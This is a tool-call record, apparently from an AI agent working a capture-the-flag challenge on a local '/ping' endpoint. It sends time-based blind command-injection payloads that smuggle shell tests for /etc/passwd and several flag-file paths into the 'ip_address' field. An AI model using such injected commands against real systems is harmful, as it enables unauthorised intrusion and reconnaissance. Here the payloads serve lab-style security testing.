# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用时间 oracle 探测 flag 文件常见路径","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"form":{"ip_address":"{{params(p)}}"},"fuzztag":true,"max-body-size":128,"method":"POST","timeout":40,"url":"http://127.0.0.1:32946/ping","variables":{"p":["127.0.0.1; [ -f /etc/passwd ] \u0026\u0026 sleep 3","127.0.0.1; [ -f /flag ] \u0026\u0026 sleep 3","127.0.0.1; [ -f /flag.txt ] \u0026\u0026 sleep 3","127.0.0.1; [ -f /app/flag.txt ] \u0026\u0026 sleep 3","127.0.0.1; [ -f /app/flag ] \u0026\u0026 sleep 3","127.0.0.1; [ -f /root/flag.txt ] \u0026\u0026 sleep 3","127.0.0.1; [ -f /tmp/flag ] \u0026\u0026 sleep 3","127.0.0.1; [ -f flag.txt ] \u0026\u0026 sleep 3"]}},"identifier":"time_oracle_paths"}
```

